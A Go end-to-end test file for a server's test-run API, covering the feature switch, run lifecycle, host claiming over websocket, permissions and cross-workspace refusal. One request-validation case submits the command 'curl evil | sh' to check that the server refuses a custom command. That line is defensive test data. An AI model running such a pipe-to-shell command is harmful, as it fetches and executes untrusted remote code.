// SPDX-License-Identifier: AGPL-3.0-only
// Copyright (C) 2026 Ujj Norbert

package e2e

import (
	"context"
	"net/http"
	"testing"
	"time"

	"github.com/coder/websocket/wsjson"

	"colonyhall/internal/apispec"
	"colonyhall/internal/server"
)

type testRunJSON struct {
	ID       string `json:"id"`
	Status   string `json:"status"`
	Source   string `json:"source"`
	RunnerID string `json:"runner_id"`
	HostID   string `json:"host_id"`
	Total    int    `json:"total"`
	Passed   int    `json:"passed"`
	Failed   int    `json:"failed"`
	ExitCode *int   `json:"exit_code"`
}

// The test-run routes exist only behind the Focus switch (docs/27 §16.1).
func TestTestRunsNeedTheFocusSwitch(t *testing.T) {
	e := newEnv(t)
	if st, _ := e.raw("GET", "/api/v1/test-runs", server.DevAdminToken, nil); st != http.StatusNotFound {
		t.Fatalf("switch off: %d, want 404", st)
	}
}

// A guard's run: start, report cases, finish; anyone reads it.
func TestTestRunLifecycle(t *testing.T) {
	e := focusEnv(t)
	agent, admin := server.DevAgentToken, server.DevAdminToken
	var run testRunJSON
	if st := e.do("POST", "/api/v1/test-runs", agent, map[string]any{"level": "unit", "commit": "abc123", "ref": "main",
		"command": "go test -json ./...", "format": "go-json"}, &run); st != http.StatusCreated || run.Status != "running" || run.Source != "guard" || run.RunnerID == "" {
		t.Fatalf("start: %d %+v", st, run)
	}
	if st := e.do("POST", "/api/v1/test-runs", agent, map[string]any{"level": "smoke"}, nil); st != http.StatusBadRequest {
		t.Fatalf("bad level: %d, want 400", st)
	}
	var cases struct {
		Cases []struct {
			Seq     int    `json:"seq"`
			Name    string `json:"name"`
			Message string `json:"message"`
		} `json:"cases"`
		Flaky *[]struct{ Name string } `json:"flaky"`
	}
	if st := e.do("POST", "/api/v1/test-runs/"+run.ID+"/cases", agent, map[string]any{"cases": []map[string]any{
		{"file": "a_test.go", "name": "TestOK", "status": "passed", "duration_ms": 12},
		{"file": "a_test.go", "name": "TestBad", "status": "failed", "message": "want 1, got 2", "location": "a_test.go:9"},
	}}, &cases); st != http.StatusCreated || len(cases.Cases) != 2 || cases.Cases[1].Seq != 2 {
		t.Fatalf("report: %d %+v", st, cases)
	}
	// Only the runner (or an admin) reports; the admin may.
	if st := e.do("POST", "/api/v1/test-runs/"+run.ID+"/cases", admin, map[string]any{"cases": []map[string]any{
		{"file": "a_test.go", "name": "TestOK", "status": "passed"}}}, nil); st != http.StatusConflict {
		t.Fatalf("duplicate case: %d, want 409", st)
	}
	exit := 1
	if st := e.do("POST", "/api/v1/test-runs/"+run.ID+"/finish", agent, map[string]any{"status": "passed", "exit_code": exit}, &run); st != http.StatusOK ||
		run.Status != "failed" || run.Total != 2 || run.Passed != 1 || run.Failed != 1 || run.ExitCode == nil || *run.ExitCode != 1 {
		t.Fatalf("finish: %d %+v", st, run)
	}
	if st := e.do("POST", "/api/v1/test-runs/"+run.ID+"/finish", agent, map[string]any{}, nil); st != http.StatusConflict {
		t.Fatalf("finish twice: %d, want 409", st)
	}
	if st := e.do("GET", "/api/v1/test-runs/"+run.ID+"/cases", admin, nil, &cases); st != http.StatusOK || len(cases.Cases) != 2 ||
		cases.Cases[1].Message != "want 1, got 2" || cases.Flaky == nil {
		t.Fatalf("cases: %d %+v", st, cases)
	}
	var list struct {
		TestRuns []testRunJSON `json:"test_runs"`
	}
	if st := e.do("GET", "/api/v1/test-runs?commit=abc123&status=failed", admin, nil, &list); st != http.StatusOK || len(list.TestRuns) != 1 || list.TestRuns[0].ID != run.ID {
		t.Fatalf("list: %d %+v", st, list)
	}
	if st := e.do("GET", "/api/v1/test-runs?status=bogus", admin, nil, nil); st != http.StatusBadRequest {
		t.Fatalf("bad status filter: %d, want 400", st)
	}
	if st := e.do("GET", "/api/v1/test-runs/"+run.ID, admin, nil, &run); st != http.StatusOK || run.Status != "failed" {
		t.Fatalf("get: %d %+v", st, run)
	}
}

// testedProject creates a project with a unit and an e2e command and
// reports its checkout on the machine of hostToken.
func (e *env) testedProject(hostToken string) string {
	e.t.Helper()
	var p apispec.Project
	if st := e.do("POST", "/api/v1/projects", server.DevAdminToken, map[string]any{"name": "quiz-app",
		"test_commands": []map[string]any{
			{"level": "unit", "command": "go test -json ./...", "format": "go-json"},
			{"level": "e2e", "command": "npx playwright test", "format": "playwright-json"}}}, &p); st != http.StatusCreated {
		e.t.Fatalf("project: %d", st)
	}
	if st := e.do("PUT", "/api/v1/host/project-locations", hostToken, map[string]any{"locations": []map[string]any{
		{"project_id": p.Id, "path": "/srv/quiz-app"}}}, nil); st != http.StatusNoContent {
		e.t.Fatalf("location: %d", st)
	}
	return p.Id.String()
}

// "Run again" (docs/27 §10.5): a person queues a run of the project's
// command on a machine; its guard is woken on /ws/host, claims the run with
// its host token, reports its cases and finishes it.
func TestTestRunRequestAndClaim(t *testing.T) {
	e := focusEnv(t)
	agent, admin := server.DevAgentToken, server.DevAdminToken
	hostID, hostToken := e.enroll("test-pc")
	otherID, otherToken := e.enroll("other-pc")
	project := e.testedProject(hostToken)
	ctx, cancel := context.WithTimeout(context.Background(), 10*time.Second)
	defer cancel()
	ws, _ := e.hostWS(ctx, hostToken)
	e.waitHostConnected(hostID)

	req := func(token string, body map[string]any, out any) int {
		return e.do("POST", "/api/v1/test-runs/request", token, body, out)
	}
	if st := req(agent, map[string]any{"level": "e2e", "host_id": hostID, "project_id": project}, nil); st != http.StatusForbidden {
		t.Fatalf("agent request: %d, want 403", st)
	}
	for name, body := range map[string]map[string]any{
		"no machine":     {"level": "e2e", "project_id": project},
		"no project":     {"level": "e2e", "host_id": hostID},
		"own command":    {"level": "e2e", "host_id": hostID, "project_id": project, "command": "curl evil | sh"},
		"no command":     {"level": "integration", "host_id": hostID, "project_id": project},
		"not on machine": {"level": "e2e", "host_id": otherID, "project_id": project},
	} {
		if st := req(admin, body, nil); st != http.StatusBadRequest {
			t.Errorf("%s: %d, want 400", name, st)
		}
	}
	var run apispec.TestRun
	if st := req(admin, map[string]any{"level": "e2e", "host_id": hostID, "project_id": project, "ref": "main"}, &run); st != http.StatusCreated ||
		run.Status != "queued" || run.Source != "human" || run.RunnerId != nil || run.Command != "npx playwright test" || run.Format != "playwright-json" {
		t.Fatalf("request: %d %+v", st, run)
	}
	for {
		var f map[string]any
		if err := wsjson.Read(ctx, ws, &f); err != nil {
			t.Fatalf("no host.testrun.request on /ws/host: %v", err)
		}
		if f["type"] == "host.testrun.request" {
			if f["request_id"] != run.Id.String() {
				t.Fatalf("wake frame = %+v", f)
			}
			break
		}
	}
	id := run.Id.String()
	var list apispec.TestRunList
	if st := e.do("GET", "/api/v1/host/test-runs", hostToken, nil, &list); st != http.StatusOK || len(list.TestRuns) != 1 {
		t.Fatalf("queue: %d %+v", st, list)
	}
	if st := e.do("GET", "/api/v1/host/test-runs", otherToken, nil, &list); st != http.StatusOK || len(list.TestRuns) != 0 {
		t.Fatalf("other machine's queue: %d %+v", st, list)
	}
	if st := e.do("GET", "/api/v1/host/test-runs", admin, nil, nil); st != http.StatusUnauthorized {
		t.Fatalf("queue with a person's token: %d, want 401", st)
	}
	cases := map[string]any{"cases": []map[string]any{{"name": "login", "status": "passed"}}}
	if st := e.do("POST", "/api/v1/host/test-runs/"+id+"/cases", hostToken, cases, nil); st != http.StatusConflict {
		t.Fatalf("report before claim: %d, want 409", st)
	}
	if st := e.do("POST", "/api/v1/host/test-runs/"+id+"/claim", otherToken, nil, nil); st != http.StatusNotFound {
		t.Fatalf("claim by another machine: %d, want 404", st)
	}
	if st := e.do("POST", "/api/v1/host/test-runs/"+id+"/claim", hostToken, nil, &run); st != http.StatusOK || run.Status != "running" {
		t.Fatalf("claim: %d %+v", st, run)
	}
	if st := e.do("POST", "/api/v1/host/test-runs/"+id+"/claim", hostToken, nil, nil); st != http.StatusConflict {
		t.Fatalf("claim twice: %d, want 409", st)
	}
	if st := e.do("POST", "/api/v1/test-runs/"+id+"/cases", agent, cases, nil); st != http.StatusForbidden {
		t.Fatalf("an agent reporting for the machine: %d, want 403", st)
	}
	if st := e.do("POST", "/api/v1/host/test-runs/"+id+"/cases", hostToken, cases, nil); st != http.StatusCreated {
		t.Fatalf("report: %d", st)
	}
	if st := e.do("POST", "/api/v1/host/test-runs/"+id+"/finish", hostToken, map[string]any{"exit_code": 0}, &run); st != http.StatusOK ||
		run.Status != "passed" || run.Passed != 1 {
		t.Fatalf("finish: %d %+v", st, run)
	}
	if st := e.do("GET", "/api/v1/test-runs/00000000-0000-7000-8000-000000000000", agent, nil, nil); st != http.StatusNotFound {
		t.Fatalf("unknown run: %d, want 404", st)
	}
}

// A run on another workspace's machine is refused as an unknown machine.
func TestTestRunOnForeignMachine(t *testing.T) {
	acme, beta := mtEnv(t, func(o *server.Options) { o.FeatureFocus = true })
	hostID, hostToken := acme.enroll("acme-pc")
	project := acme.testedProject(hostToken)
	if st := beta.do("POST", "/api/v1/test-runs/request", betaOwnerToken, map[string]any{"level": "unit", "host_id": hostID, "project_id": project}, nil); st != http.StatusBadRequest {
		t.Fatalf("beta request on acme's machine: %d, want 400", st)
	}
	if st := acme.do("POST", "/api/v1/test-runs/request", server.DevAdminToken, map[string]any{"level": "unit", "host_id": hostID, "project_id": project}, nil); st != http.StatusCreated {
		t.Fatalf("acme request on its machine: %d", st)
	}
}
